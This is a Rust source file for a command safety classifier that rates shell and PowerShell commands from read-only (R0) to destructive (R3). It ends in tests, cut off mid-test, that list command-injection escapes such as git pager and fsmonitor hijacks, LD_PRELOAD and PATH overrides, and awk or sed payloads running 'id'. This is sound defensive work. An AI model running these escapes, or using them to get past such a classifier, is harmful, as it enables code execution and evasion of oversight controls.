use fe_proto::RiskLevel;
use regex::Regex;
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct CustomRule {
    pub pattern: String,
    pub is_regex: bool,
    pub risk: RiskLevel,
}

/// Command safety classifier assigning `R0`..`R3`.
/// Any unrecognized command defaults to `RiskLevel::R2`.
#[derive(Debug, Clone, Default)]
pub struct SafetyClassifier {
    rules: Vec<CustomRule>,
    device_min_risk: Option<RiskLevel>,
}

impl SafetyClassifier {
    pub fn new() -> Self {
        Self::default()
    }

    pub fn with_rules(mut self, rules: Vec<CustomRule>) -> Self {
        self.rules = rules;
        self
    }

    pub fn with_device_min_risk(mut self, min_risk: Option<RiskLevel>) -> Self {
        self.device_min_risk = min_risk;
        self
    }

    pub fn classify(&self, cmd: &str) -> RiskLevel {
        let mut max_risk = if has_unquoted_background_amp(cmd) {
            RiskLevel::R2
        } else {
            RiskLevel::R0
        };
        let segments = split_compound_segments(cmd);

        if segments.is_empty() {
            return apply_min(RiskLevel::R2, self.device_min_risk);
        }

        for (idx, seg) in segments.iter().enumerate() {
            let seg_risk = if is_balanced_for_done(&segments, idx, seg) {
                RiskLevel::R0
            } else {
                self.classify_segment(seg, is_in_for_loop(&segments, idx))
            };
            if seg_risk > max_risk {
                max_risk = seg_risk;
            }
        }

        apply_min(max_risk, self.device_min_risk)
    }

    fn classify_segment(&self, raw_seg: &str, in_for_loop: bool) -> RiskLevel {
        let trimmed_raw = raw_seg.trim();
        let (unwrapped, subshell_risk) = unwrap_subshell_or_group(trimmed_raw);
        let (seg, env_risk) = strip_leading_env_assignments_with_risk(unwrapped);
        if seg.is_empty() {
            return RiskLevel::R2;
        }

        // 1. Custom configured rules take precedence.
        for rule in &self.rules {
            let matched = if rule.is_regex {
                Regex::new(&rule.pattern)
                    .map(|re| re.is_match(seg))
                    .unwrap_or(false)
            } else {
                seg.starts_with(&rule.pattern)
            };
            if matched {
                return rule.risk.max(env_risk).max(subshell_risk);
            }
        }

        let tokens = tokenize_simple(seg);
        if tokens.is_empty() {
            return RiskLevel::R2;
        }

        // Check for command substitution inside segment; unknown/nested execution is R2+.
        if seg.contains("$(") || seg.contains('`') {
            return RiskLevel::R2;
        }

        // Inside a `for <var> in <items>; do ...; done` loop:
        // - `for <ident> in ...` header is pure iteration setup (command substitution already blocked above).
        // - `do <cmd>` strips leading `do`.
        if in_for_loop && is_for_header(seg) {
            return RiskLevel::R0.max(env_risk).max(subshell_risk);
        }
        let seg_trimmed = if in_for_loop {
            strip_for_do(seg)
        } else {
            seg
        };
        let (seg_trimmed, inner_env_risk) = strip_leading_env_assignments_with_risk(seg_trimmed);
        let env_risk = env_risk.max(inner_env_risk);
        let tokens = tokenize_simple(seg_trimmed);
        if tokens.is_empty() {
            return RiskLevel::R2;
        }

        // Check redirection risk on this segment.
        let redir_risk = check_redirections(&tokens);

        let cmd_raw = tokens[0];
        let cmd_base = cmd_raw.rsplit('/').next().unwrap_or(cmd_raw);
        let cmd_lower = cmd_base.to_ascii_lowercase();
        let args = &tokens[1..];
        let seg_lower = seg_trimmed.to_ascii_lowercase();

        // 2. R3 destructive / production / registry patterns.
        if is_r3(&cmd_lower, args, &seg_lower) {
            return RiskLevel::R3;
        }

        // 3. R2 side-effecting commands.
        if is_r2(&cmd_lower, args) {
            return RiskLevel::R2;
        }

        // 4. R1 reversible sandboxed writes (/tmp/).
        let cmd_risk = if is_r1(&cmd_lower, args) {
            RiskLevel::R1
        } else if is_r0(&cmd_lower, args) {
            RiskLevel::R0
        } else {
            // Plan rule: unrecognized commands MUST be treated as R2.
            RiskLevel::R2
        };

        cmd_risk.max(redir_risk).max(env_risk).max(subshell_risk)
    }
}

fn apply_min(risk: RiskLevel, min_risk: Option<RiskLevel>) -> RiskLevel {
    match min_risk {
        Some(m) if m > risk => m,
        _ => risk,
    }
}

fn is_r3(cmd_lower: &str, args: &[&str], seg_lower: &str) -> bool {
    if cmd_lower == "rm" {
        let has_recursive = args.iter().any(|a| {
            let al = a.to_ascii_lowercase();
            al == "-rf"
                || al == "-fr"
                || al == "-r"
                || al == "--recursive"
                || (al.starts_with('-') && !al.starts_with("--") && al.contains('r'))
        });
        if has_recursive {
            return true;
        }
    }

    if cmd_lower.starts_with("mkfs")
        || matches!(
            cmd_lower,
            "shutdown" | "reboot" | "poweroff" | "halt" | "format-volume" | "clear-disk"
                | "stop-computer" | "restart-computer"
        )
    {
        return true;
    }

    if cmd_lower == "dd" && args.iter().any(|a| a.starts_with("of=")) {
        return true;
    }

    if cmd_lower == "remove-item"
        && args.iter().any(|a| a.eq_ignore_ascii_case("-recurse"))
    {
        return true;
    }

    if cmd_lower == "reg"
        && args
            .first()
            .is_some_and(|a| a.eq_ignore_ascii_case("add") || a.eq_ignore_ascii_case("delete"))
    {
        return true;
    }

    if cmd_lower == "set-itemproperty"
        && (seg_lower.contains("hklm:") || seg_lower.contains("hkcu:"))
    {
        return true;
    }

    if seg_lower.contains("drop table")
        || seg_lower.contains("drop database")
        || seg_lower.contains("truncate table")
    {
        return true;
    }

    false
}

fn is_r2(cmd_lower: &str, args: &[&str]) -> bool {
    match cmd_lower {
        "rm" | "rmdir" | "kill" | "pkill" | "killall" | "chmod" | "chown" | "chgrp"
        | "apt" | "apt-get" | "yum" | "dnf" | "pip" | "pip3" | "npm" => {
            return true;
        }
        "systemctl" => {
            return !is_readonly_systemctl(args);
        }
        "service" => {
            return !(args.len() == 2
                && !args[0].starts_with('-')
                && args[1].eq_ignore_ascii_case("status"));
        }
        "awk" | "gawk" | "mawk" | "nawk" | "sed" => {
            return true;
        }
        "find" => {
            return !is_readonly_find(args);
        }
        "tee" => {
            let targets_non_tmp = args
                .iter()
                .filter(|a| !a.starts_with('-'))
                .any(|p| !is_tmp_path(p));
            return targets_non_tmp;
        }
        "mv" | "cp" => {
            let dst = args.iter().rfind(|a| !a.starts_with('-')).copied().unwrap_or("");
            return !is_tmp_path(dst);
        }
        "curl" => {
            return !is_readonly_curl(args);
        }
        "wget" => {
            return true;
        }
        "stop-service" | "restart-service" | "start-service" | "set-service" | "new-item"
        | "set-content" | "add-content" | "remove-item" => return true,
        _ => {}
    }

    false
}

fn is_r1(cmd_lower: &str, args: &[&str]) -> bool {
    match cmd_lower {
        "mkdir" | "touch" => {
            !args.is_empty()
                && args
                    .iter()
                    .filter(|a| !a.starts_with('-'))
                    .all(|p| is_tmp_path(p))
        }
        "tee" => {
            let files: Vec<&&str> = args.iter().filter(|a| !a.starts_with('-')).collect();
            !files.is_empty() && files.iter().all(|p| is_tmp_path(p))
        }
        "mv" | "cp" => args
            .iter()
            .rfind(|a| !a.starts_with('-'))
            .is_some_and(|p| is_tmp_path(p)),
        _ => false,
    }
}

fn is_r0(cmd_lower: &str, args: &[&str]) -> bool {
    if matches!(
        cmd_lower,
        "ls" | "ll"
            | "cat"
            | "head"
            | "tail"
            | "grep"
            | "egrep"
            | "fgrep"
            | "wc"
            | "cut"
            | "tr"
            | "ps"
            | "df"
            | "du"
            | "free"
            | "uptime"
            | "uname"
            | "whoami"
            | "id"
            | "ss"
            | "netstat"
            | "lsof"
            | "stat"
            | "file"
            | "which"
            | "echo"
            | "printf"
            | "pwd"
            | "basename"
            | "dirname"
            | "readlink"
            | "realpath"
            | "diff"
            | "cmp"
            | "md5sum"
            | "sha256sum"
            | "seq"
            | "expr"
            | "test"
            | "["
            | "true"
            | "false"
            | "nl"
            | "od"
            | "hexdump"
            | "strings"
            | "jq"
            | "column"
            | "comm"
            | "paste"
            | "fold"
            | "outline"
            | "read"
            | "get-service"
            | "get-process"
            | "get-eventlog"
            | "get-winevent"
            | "get-content"
            | "get-childitem"
            | "select-string"
            | "test-netconnection"
            | "measure-object"
            | "select-object"
            | "where-object"
            | "format-table"
            | "convertto-csv"
    ) {
        return true;
    }

    match cmd_lower {
        "env" => args.is_empty(),
        "printenv" => args
            .iter()
            .all(|a| *a == "-0" || *a == "--null" || !a.starts_with('-')),
        "rg" => !args.iter().any(|a| {
            *a == "--pre" || a.starts_with("--pre=") || a.starts_with("--pre-glob")
        }),
        "sort" => is_readonly_sort(args),
        "uniq" => is_readonly_single_input(args, &["-f", "-s", "-w"]),
        "xxd" => is_readonly_single_input(args, &["-c", "-g", "-l", "-o", "-s"]),
        "find" => is_readonly_find(args),
        "curl" => is_readonly_curl(args),
        "git" => is_readonly_git(args),
        "ip" => is_readonly_ip(args),
        "hostname" => is_readonly_hostname(args),
        "date" => is_readonly_date(args),
        "systemctl" => is_readonly_systemctl(args),
        "service" => {
            args.len() == 2
                && !args[0].starts_with('-')
                && args[1].eq_ignore_ascii_case("status")
        }
        "journalctl" => !args.iter().any(|a| {
            let al = a.to_ascii_lowercase();
            al == "--flush"
                || al == "--rotate"
                || al.starts_with("--vacuum")
                || al.starts_with("--relinquish")
                || al.starts_with("--update")
                || al.starts_with("--setup")
        }),
        "xargs" => is_readonly_xargs(args),
        "foreach-object" | "%" => {
            args.len() == 1 && !args[0].contains(['{', '}', ';', '('])
        }
        _ => false,
    }
}

fn has_short_flag(arg: &str, ch: char) -> bool {
    arg.starts_with('-') && !arg.starts_with("--") && arg != "-" && arg[1..].contains(ch)
}

fn is_readonly_sort(args: &[&str]) -> bool {
    !args.iter().any(|a| {
        *a == "-o"
            || *a == "--output"
            || a.starts_with("--output=")
            || a.starts_with("--compress-program")
            || has_short_flag(a, 'o')
    })
}

fn is_readonly_single_input(args: &[&str], flags_with_value: &[&str]) -> bool {
    let mut positional = 0usize;
    let mut i = 0usize;
    let mut end_of_opts = false;
    while i < args.len() {
        let tok = args[i];
        if !end_of_opts && tok == "--" {
            end_of_opts = true;
            i += 1;
            continue;
        }
        if !end_of_opts && flags_with_value.contains(&tok) {
            i += 2;
            continue;
        }
        if !end_of_opts && tok.starts_with('-') && tok != "-" {
            i += 1;
            continue;
        }
        positional += 1;
        if positional > 1 {
            return false;
        }
        i += 1;
    }
    true
}

fn is_readonly_find(args: &[&str]) -> bool {
    !args.iter().any(|a| {
        let al = a.to_ascii_lowercase();
        matches!(
            al.as_str(),
            "-delete" | "-exec" | "-execdir" | "-ok" | "-okdir" | "-fls"
        ) || al.starts_with("-fprint")
    })
}

fn is_readonly_curl(args: &[&str]) -> bool {
    let mut i = 0usize;
    while i < args.len() {
        let tok = args[i];
        let lower = tok.to_ascii_lowercase();
        if matches!(
            lower.as_str(),
            "--output"
                | "--remote-name"
                | "--remote-name-all"
                | "--remote-header-name"
                | "--upload-file"
                | "--data"
                | "--data-raw"
                | "--data-binary"
                | "--data-urlencode"
                | "--data-ascii"
                | "--json"
                | "--form"
                | "--form-string"
                | "--dump-header"
                | "--cookie-jar"
                | "--config"
                | "--trace"
                | "--trace-ascii"
                | "--stderr"
                | "--etag-save"
                | "--hsts"
                | "--alt-svc"
        ) || lower.starts_with("--output=")
            || lower.starts_with("--upload-file=")
            || lower.starts_with("--data")
            || lower.starts_with("--json=")
            || lower.starts_with("--form")
            || lower.starts_with("--dump-header=")
            || lower.starts_with("--cookie-jar=")
            || lower.starts_with("--config=")
            || lower.starts_with("--trace")
            || lower.starts_with("--stderr=")
            || lower.starts_with("--etag-save=")
            || lower.starts_with("--hsts=")
            || lower.starts_with("--alt-svc=")
        {
            return false;
        }
        if tok == "-X" || lower == "--request" {
            let Some(method) = args.get(i + 1) else {
                return false;
            };
            let m = method.trim_matches(['\'', '"']).to_ascii_uppercase();
            if m != "GET" && m != "HEAD" {
                return false;
            }
            i += 2;
            continue;
        }
        if let Some(m) = lower.strip_prefix("--request=") {
            let m = m.trim_matches(['\'', '"']);
            if m != "get" && m != "head" {
                return false;
            }
            i += 1;
            continue;
        }
        if tok.starts_with('-') && !tok.starts_with("--") && tok != "-" {
            if let Some(rest) = tok.strip_prefix("-X") {
                if !rest.is_empty() {
                    let m = rest.trim_matches(['\'', '"']).to_ascii_uppercase();
                    if m != "GET" && m != "HEAD" {
                        return false;
                    }
                    i += 1;
                    continue;
                }
            }
            for forbidden in ['o', 'O', 'T', 'd', 'F', 'D', 'c', 'K', 'J', 'X'] {
                if has_short_flag(tok, forbidden) {
                    return false;
                }
            }
        }
        i += 1;
    }
    true
}

fn is_readonly_systemctl(args: &[&str]) -> bool {
    let mut i = 0usize;
    while i < args.len() {
        let tok = args[i];
        if matches!(
            tok,
            "--no-pager" | "--full" | "-l" | "--all" | "-a" | "--plain" | "--quiet" | "-q"
        ) {
            i += 1;
            continue;
        }
        if tok.starts_with('-') {
            return false;
        }
        let sub = tok.to_ascii_lowercase();
        let rest = &args[i + 1..];
        return matches!(
            sub.as_str(),
            "status"
                | "is-active"
                | "is-enabled"
                | "is-failed"
                | "list-units"
                | "list-unit-files"
                | "list-timers"
                | "list-sockets"
                | "show"
                | "cat"
        ) && !rest.iter().any(|a| a.starts_with("--root"));
    }
    false
}

fn is_readonly_ip(args: &[&str]) -> bool {
    let mut i = 0usize;
    while i < args.len() {
        let tok = args[i];
        let lower = tok.to_ascii_lowercase();
        if matches!(
            lower.as_str(),
            "-4" | "-6"
                | "-br"
                | "-brief"
                | "-c"
                | "-color"
                | "-d"
                | "-details"
                | "-h"
                | "-human"
                | "-j"
                | "-json"
                | "-o"
                | "-oneline"
                | "-p"
                | "-pretty"
                | "-r"
                | "-resolve"
                | "-s"
                | "-stats"
                | "-statistics"
        ) || lower.starts_with("-color=")
        {
            i += 1;
            continue;
        }
        if tok.starts_with('-') {
            return false;
        }
        let obj = lower;
        if !matches!(
            obj.as_str(),
            "addr"
                | "address"
                | "a"
                | "route"
                | "r"
                | "link"
                | "l"
                | "neigh"
                | "neighbour"
                | "rule"
                | "maddr"
                | "tunnel"
        ) {
            return false;
        }
        let rest = &args[i + 1..];
        if rest.is_empty() {
            return true;
        }
        let act = rest[0].to_ascii_lowercase();
        if !matches!(act.as_str(), "show" | "list") {
            return false;
        }
        return !rest[1..].iter().any(|a| {
            matches!(
                a.to_ascii_lowercase().as_str(),
                "set"
                    | "add"
                    | "del"
                    | "delete"
                    | "change"
                    | "replace"
                    | "flush"
                    | "save"
                    | "restore"
            )
        });
    }
    false
}

fn is_readonly_hostname(args: &[&str]) -> bool {
    args.iter().all(|a| {
        matches!(
            *a,
            "-f" | "--fqdn"
                | "--long"
                | "-s"
                | "--short"
                | "-i"
                | "--ip-address"
                | "-I"
                | "--all-ip-addresses"
                | "-d"
                | "--domain"
                | "-a"
                | "--alias"
        )
    })
}

fn is_readonly_date(args: &[&str]) -> bool {
    let mut i = 0usize;
    while i < args.len() {
        let tok = args[i];
        if matches!(
            tok,
            "-u" | "--utc"
                | "--universal"
                | "-R"
                | "--rfc-email"
                | "--rfc-2822"
                | "-I"
                | "-Is"
                | "-Im"
                | "-Ih"
                | "-Id"
                | "--iso-8601"
        ) || tok.starts_with("--iso-8601=")
            || tok.starts_with("--rfc-3339=")
            || tok.starts_with("--date=")
            || tok.starts_with("--reference=")
        {
            i += 1;
            continue;
        }
        if matches!(tok, "-d" | "--date" | "-r" | "--reference") {
            if i + 1 >= args.len() {
                return false;
            }
            i += 2;
            continue;
        }
        let unquoted = tok.trim_matches(['\'', '"']);
        if unquoted.starts_with('+') {
            i += 1;
            continue;
        }
        return false;
    }
    true
}

fn is_readonly_xargs(args: &[&str]) -> bool {
    let mut i = 0usize;
    while i < args.len() {
        let tok = args[i];
        if matches!(
            tok,
            "-0" | "--null" | "-r" | "--no-run-if-empty" | "-t" | "--verbose"
        ) {
            i += 1;
            continue;
        }
        if matches!(
            tok,
            "-I" | "-L"
                | "-n"
                | "-P"
                | "-s"
                | "-a"
                | "-d"
                | "-E"
                | "--max-args"
                | "--max-procs"
                | "--max-lines"
                | "--replace"
                | "--arg-file"
                | "--delimiter"
        ) {
            if i + 1 >= args.len() {
                return false;
            }
            i += 2;
            continue;
        }
        if tok.starts_with("--max-args=")
            || tok.starts_with("--max-procs=")
            || tok.starts_with("--max-lines=")
            || tok.starts_with("--replace=")
            || tok.starts_with("--arg-file=")
            || tok.starts_with("--delimiter=")
        {
            i += 1;
            continue;
        }
        if tok == "--" {
            i += 1;
            break;
        }
        if tok.starts_with('-') {
            return false;
        }
        break;
    }
    if i >= args.len() {
        // Bare `xargs` defaults to `echo`, which is read-only.
        return true;
    }
    let inner_raw = args[i];
    let inner_base = inner_raw.rsplit('/').next().unwrap_or(inner_raw);
    let inner_lower = inner_base.to_ascii_lowercase();
    let inner_args = &args[i + 1..];
    matches!(
        inner_lower.as_str(),
        "grep"
            | "egrep"
            | "fgrep"
            | "rg"
            | "ls"
            | "wc"
            | "stat"
            | "du"
            | "cat"
            | "head"
            | "tail"
            | "file"
            | "md5sum"
            | "sha256sum"
    ) && !is_r2(&inner_lower, inner_args)
        && is_r0(&inner_lower, inner_args)
}

fn is_readonly_git(args: &[&str]) -> bool {
    let mut i = 0usize;
    while i < args.len() {
        let tok = args[i];
        // Strictly reject -c, -C, --config-env, --exec-path, -p, --paginate, --git-dir, --work-tree.
        if matches!(tok, "--no-pager" | "--no-optional-locks") {
            i += 1;
            continue;
        }
        if tok.starts_with('-') {
            return false;
        }
        let sub = tok.to_ascii_lowercase();
        let rest = &args[i + 1..];
        return match sub.as_str() {
            "status" | "rev-parse" | "ls-files" | "describe" => {
                !rest.iter().any(|a| a.starts_with("--output"))
            }
            "diff" | "log" | "show" | "blame" | "shortlog" => !rest.iter().any(|a| {
                a.starts_with("--output") || *a == "--ext-diff" || *a == "--textconv"
            }),
            "grep" => !rest.iter().any(|a| {
                a.starts_with("--output")
                    || *a == "--ext-diff"
                    || *a == "--textconv"
                    || *a == "-O"
                    || a.starts_with("--open-files-in-pager")
                    || has_short_flag(a, 'O')
            }),
            "branch" => {
                let flags_ok = rest.iter().filter(|a| a.starts_with('-')).all(|a| {
                    matches!(
                        *a,
                        "-a" | "--all"
                            | "-r"
                            | "--remotes"
                            | "-v"
                            | "-vv"
                            | "--verbose"
                            | "--list"
                            | "--show-current"
                            | "--contains"
                            | "--no-contains"
                            | "--merged"
                            | "--no-merged"
                            | "--points-at"
                            | "--color"
                            | "--no-color"
                            | "--column"
                            | "--no-column"
                            | "--abbrev"
                            | "--no-abbrev"
                    ) || a.starts_with("--format=")
                        || a.starts_with("--sort=")
                        || a.starts_with("--color=")
                        || a.starts_with("--abbrev=")
                        || a.starts_with("--points-at=")
                        || a.starts_with("--contains=")
                        || a.starts_with("--no-contains=")
                        || a.starts_with("--merged=")
                        || a.starts_with("--no-merged=")
                });
                let has_positional = rest.iter().any(|a| !a.starts_with('-'));
                let query_mode = rest.iter().any(|a| {
                    matches!(
                        *a,
                        "--list"
                            | "--contains"
                            | "--no-contains"
                            | "--merged"
                            | "--no-merged"
                            | "--points-at"
                    )
                });
                flags_ok && (!has_positional || query_mode)
            }
            _ => false,
        };
    }
    false
}

fn check_redirections(tokens: &[&str]) -> RiskLevel {
    let mut risk = RiskLevel::R0;
    let mut i = 0;
    while i < tokens.len() {
        let tok = tokens[i];
        // Ignore fd duplication / null redirects like 2>&1, >&2, >/dev/null, 2>/dev/null.
        if tok == "2>&1" || tok == ">&2" || tok.ends_with("/dev/null") {
            i += 1;
            continue;
        }
        if tok == ">" || tok == ">>" || tok == "1>" || tok == "1>>" {
            if let Some(target) = tokens.get(i + 1) {
                if *target == "/dev/null" {
                    i += 2;
                    continue;
                }
                if is_tmp_path(target) {
                    risk = risk.max(RiskLevel::R1);
                } else {
                    return RiskLevel::R2;
                }
                i += 2;
                continue;
            }
            return RiskLevel::R2;
        }
        if let Some(target) = tok.strip_prefix(">>").or_else(|| tok.strip_prefix('>')) {
            if !target.is_empty() && !target.starts_with('&') && target != "/dev/null" {
                if is_tmp_path(target) {
                    risk = risk.max(RiskLevel::R1);
                } else {
                    return RiskLevel::R2;
                }
            }
        }
        i += 1;
    }
    risk
}

fn is_for_header(seg: &str) -> bool {
    let tokens = tokenize_simple(seg);
    tokens.len() >= 4
        && tokens[0] == "for"
        && tokens[2] == "in"
        && !tokens[1].is_empty()
        && tokens[1]
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '_')
}

fn has_for_do_prefix(seg: &str) -> bool {
    let s = strip_leading_env_assignments(seg.trim());
    s.strip_prefix("do")
        .is_some_and(|rest| rest.starts_with(char::is_whitespace))
}

fn is_in_for_loop(segments: &[String], idx: usize) -> bool {
    let mut depth = 0usize;
    for (i, seg) in segments.iter().enumerate() {
        let s = strip_leading_env_assignments(seg.trim());
        if is_for_header(s) && segments.get(i + 1).is_some_and(|next| has_for_do_prefix(next)) {
            depth += 1;
            if i == idx {
                return true;
            }
            continue;
        }
        if depth > 0 && s == "done" {
            if i == idx {
                return true;
            }
            depth -= 1;
            continue;
        }
        if i == idx {
            return depth > 0;
        }
    }
    false
}

fn is_balanced_for_done(segments: &[String], idx: usize, seg: &str) -> bool {
    strip_leading_env_assignments(seg.trim()) == "done" && is_in_for_loop(segments, idx)
}

fn strip_for_do(s: &str) -> &str {
    if let Some(rest) = s.strip_prefix("do") {
        if rest.starts_with(char::is_whitespace) {
            return rest.trim_start();
        }
    }
    s
}

fn is_tmp_path(p: &str) -> bool {
    let trimmed = p.trim_matches(|c| c == '\'' || c == '"');
    trimmed == "/tmp" || trimmed.starts_with("/tmp/")
}

fn strip_leading_env_assignments(s: &str) -> &str {
    strip_leading_env_assignments_with_risk(s).0
}

fn is_safe_r0_env_var(name: &str) -> bool {
    matches!(
        name,
        "LANG"
            | "LC_ALL"
            | "LC_CTYPE"
            | "LC_COLLATE"
            | "LC_MESSAGES"
            | "LC_NUMERIC"
            | "LC_TIME"
            | "TZ"
            | "TERM"
            | "NO_COLOR"
            | "FORCE_COLOR"
            | "COLUMNS"
            | "LINES"
    )
}

fn strip_leading_env_assignments_with_risk(mut s: &str) -> (&str, RiskLevel) {
    let mut risk = RiskLevel::R0;
    loop {
        let Some((first, rest)) = split_first_ws(s) else {
            return (s, risk);
        };
        if let Some((k, _)) = first.split_once('=') {
            if !k.is_empty()
                && !k.as_bytes()[0].is_ascii_digit()
                && k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
            {
                if !is_safe_r0_env_var(k) {
                    risk = RiskLevel::R2;
                }
                s = rest.trim_start();
                continue;
            }
        }
        return (s, risk);
    }
}

fn unwrap_subshell_or_group(mut s: &str) -> (&str, RiskLevel) {
    let mut risk = RiskLevel::R0;
    loop {
        let trimmed = s.trim();
        if let Some(inner) = trimmed.strip_prefix('(') {
            risk = RiskLevel::R2;
            s = inner.strip_suffix(')').unwrap_or(inner).trim();
            continue;
        }
        if let Some(inner) = trimmed.strip_prefix('{') {
            if inner.is_empty() || inner.starts_with(char::is_whitespace) {
                risk = RiskLevel::R2;
                s = inner.strip_suffix('}').unwrap_or(inner).trim();
                continue;
            }
        }
        return (trimmed, risk);
    }
}

fn has_unquoted_background_amp(cmd: &str) -> bool {
    let bytes = cmd.as_bytes();
    let mut i = 0usize;
    let mut quote: Option<u8> = None;
    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = quote {
            if b == b'\\' && q == b'"' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if b == b'\'' || b == b'"' {
            quote = Some(b);
            i += 1;
            continue;
        }
        if b == b'&' {
            if i + 1 < bytes.len() && bytes[i + 1] == b'&' {
                i += 2;
                continue;
            }
            let prev_redir = i > 0 && matches!(bytes[i - 1], b'>' | b'<');
            if !prev_redir {
                return true;
            }
        }
        i += 1;
    }
    false
}

fn split_first_ws(s: &str) -> Option<(&str, &str)> {
    let s = s.trim_start();
    if s.is_empty() {
        return None;
    }
    match s.find(char::is_whitespace) {
        Some(idx) => Some((&s[..idx], &s[idx..])),
        None => Some((s, "")),
    }
}

/// Split compound shell pipelines/chains (`|`, `;`, `&&`, `||`) outside quotes.
fn split_compound_segments(cmd: &str) -> Vec<String> {
    let bytes = cmd.as_bytes();
    let mut segments = Vec::new();
    let mut start = 0usize;
    let mut i = 0usize;
    let mut quote: Option<u8> = None;

    while i < bytes.len() {
        let b = bytes[i];
        if let Some(q) = quote {
            if b == b'\\' && q == b'"' && i + 1 < bytes.len() {
                i += 2;
                continue;
            }
            if b == q {
                quote = None;
            }
            i += 1;
            continue;
        }
        if b == b'\'' || b == b'"' {
            quote = Some(b);
            i += 1;
            continue;
        }
        let is_amp_sep = b == b'&'
            && !(i > 0 && matches!(bytes[i - 1], b'>' | b'<'))
            && !(i + 1 < bytes.len() && bytes[i + 1] == b'>');
        if b == b'|' || b == b';' || b == b'\n' || b == b'\r' || is_amp_sep {
            let seg = cmd[start..i].trim();
            if !seg.is_empty() {
                segments.push(seg.to_string());
            }
            if (b == b'|' || b == b'&') && i + 1 < bytes.len() && bytes[i + 1] == b {
                i += 2;
            } else {
                i += 1;
            }
            start = i;
            continue;
        }
        i += 1;
    }
    let tail = cmd[start..].trim();
    if !tail.is_empty() {
        segments.push(tail.to_string());
    }
    segments
}

fn tokenize_simple(s: &str) -> Vec<&str> {
    let bytes = s.as_bytes();
    let mut tokens = Vec::new();
    let mut i = 0usize;
    while i < bytes.len() {
        while i < bytes.len() && bytes[i].is_ascii_whitespace() {
            i += 1;
        }
        if i >= bytes.len() {
            break;
        }
        let start = i;
        let mut quote: Option<u8> = None;
        while i < bytes.len() {
            let b = bytes[i];
            if let Some(q) = quote {
                if b == b'\\' && q == b'"' && i + 1 < bytes.len() {
                    i += 2;
                    continue;
                }
                if b == q {
                    quote = None;
                }
                i += 1;
            } else if b == b'\'' || b == b'"' {
                quote = Some(b);
                i += 1;
            } else if b.is_ascii_whitespace() {
                break;
            } else {
                i += 1;
            }
        }
        tokens.push(&s[start..i]);
    }
    tokens
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn classify_read_only_write_and_destructive_commands() {
        let c = SafetyClassifier::new();
        assert_eq!(c.classify("ls -la /var/log/nginx"), RiskLevel::R0);
        assert_eq!(
            c.classify("grep -oE 'upstream: \"[^\"]+\"' /tmp/err.log | sort | uniq -c"),
            RiskLevel::R0
        );
        assert_eq!(c.classify("systemctl status nginx"), RiskLevel::R0);
        assert_eq!(
            c.classify("Get-Service backend | % Status"),
            RiskLevel::R0
        );

        assert_eq!(c.classify("touch /tmp/probe.ok"), RiskLevel::R1);
        assert_eq!(c.classify("echo hi > /tmp/test.txt"), RiskLevel::R1);

        assert_eq!(c.classify("systemctl restart nginx"), RiskLevel::R2);
        assert_eq!(c.classify("Stop-Service backend"), RiskLevel::R2);
        assert_eq!(c.classify("curl -X POST https://example.com/hook"), RiskLevel::R2);
        // Unknown command MUST default to R2.
        assert_eq!(c.classify("some_custom_admin_tool --apply"), RiskLevel::R2);
        // Pipeline takes max risk across stages.
        assert_eq!(
            c.classify("cat /etc/hosts | tee /etc/hosts.bak"),
            RiskLevel::R2
        );

        assert_eq!(c.classify("for f in deploy/nodes/*.ini; do echo \"== $f\"; cat \"$f\"; done"), RiskLevel::R0);
        assert_eq!(c.classify("for f in *.tmp; do rm \"$f\"; done"), RiskLevel::R2);
        assert_eq!(c.classify("for f in *; do rm -rf \"$f\"; done"), RiskLevel::R3);
        assert_eq!(c.classify("for x in $(ls); do cat \"$x\"; done"), RiskLevel::R2);
        assert_eq!(c.classify("done"), RiskLevel::R2);
        assert_eq!(c.classify("for f in a b; cat \"$f\""), RiskLevel::R2);
        assert_eq!(c.classify("for f in a b; do cat \"$f\"; done; unknown_cmd"), RiskLevel::R2);

        assert_eq!(c.classify("rm -rf /tmp/ferrite-bench/sentinel"), RiskLevel::R3);
        assert_eq!(c.classify("Remove-Item -Recurse C:\\Temp"), RiskLevel::R3);
        assert_eq!(c.classify("DROP TABLE users;"), RiskLevel::R3);

        // Read-only git commands are R0; mutating or config/pager-injecting git commands remain R2.
        assert_eq!(c.classify("git status --short"), RiskLevel::R0);
        assert_eq!(c.classify("git diff HEAD~1"), RiskLevel::R0);
        assert_eq!(c.classify("git --no-pager log -n 5 --oneline"), RiskLevel::R0);
        assert_eq!(c.classify("git branch --show-current"), RiskLevel::R0);
        assert_eq!(c.classify("git branch --list 'feat/*'"), RiskLevel::R0);
        assert_eq!(c.classify("git branch -D feature"), RiskLevel::R2);
        assert_eq!(c.classify("git branch new-branch"), RiskLevel::R2);
        assert_eq!(c.classify("git checkout -- ."), RiskLevel::R2);
        assert_eq!(c.classify("git reset --hard"), RiskLevel::R2);
    }

    #[test]
    fn security_regressions_block_r0_command_and_write_escapes() {
        let c = SafetyClassifier::new();

        // 1. git -c / --exec-path / -p / -C / --output / env-injected git config must all be R2.
        for cmd in [
            "git -c core.pager='sh -c id' -p log",
            "git -c core.fsmonitor='sh -c id' status",
            "git --config-env=core.pager=EVIL log",
            "git --exec-path=/tmp status",
            "git -p log",
            "git --paginate diff",
            "git -C /tmp status",
            "git --git-dir=/tmp/.git status",
            "git diff --output=/tmp/leak.patch",
            "git grep -O needle",
            "GIT_PAGER=evil git log",
            "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.fsmonitor GIT_CONFIG_VALUE_0=evil git status",
        ] {
            assert_eq!(c.classify(cmd), RiskLevel::R2, "expected R2 for: {cmd}");
        }

        // 2. env <cmd>, awk, and scripted sed must default to R2; bare `env` remains R0.
        assert_eq!(c.classify("env"), RiskLevel::R0);
        assert_eq!(c.classify("LC_ALL=C sort -u /var/log/app.log"), RiskLevel::R0);
        for cmd in [
            "env id",
            "env -i sh -c id",
            "LD_PRELOAD=/tmp/x.so ls",
            "PATH=/tmp ls",
            "awk 'BEGIN{system(\"id\")}'",
            "awk '{print > \"pwned.txt\"}' input.txt",
            "sed 'w pwned.txt' input.txt",
            "sed 'e id' input.txt",
            "sed 's/a/b/e' input.txt",
            "sed -i 's/a/b/g' input.txt",
        ] {
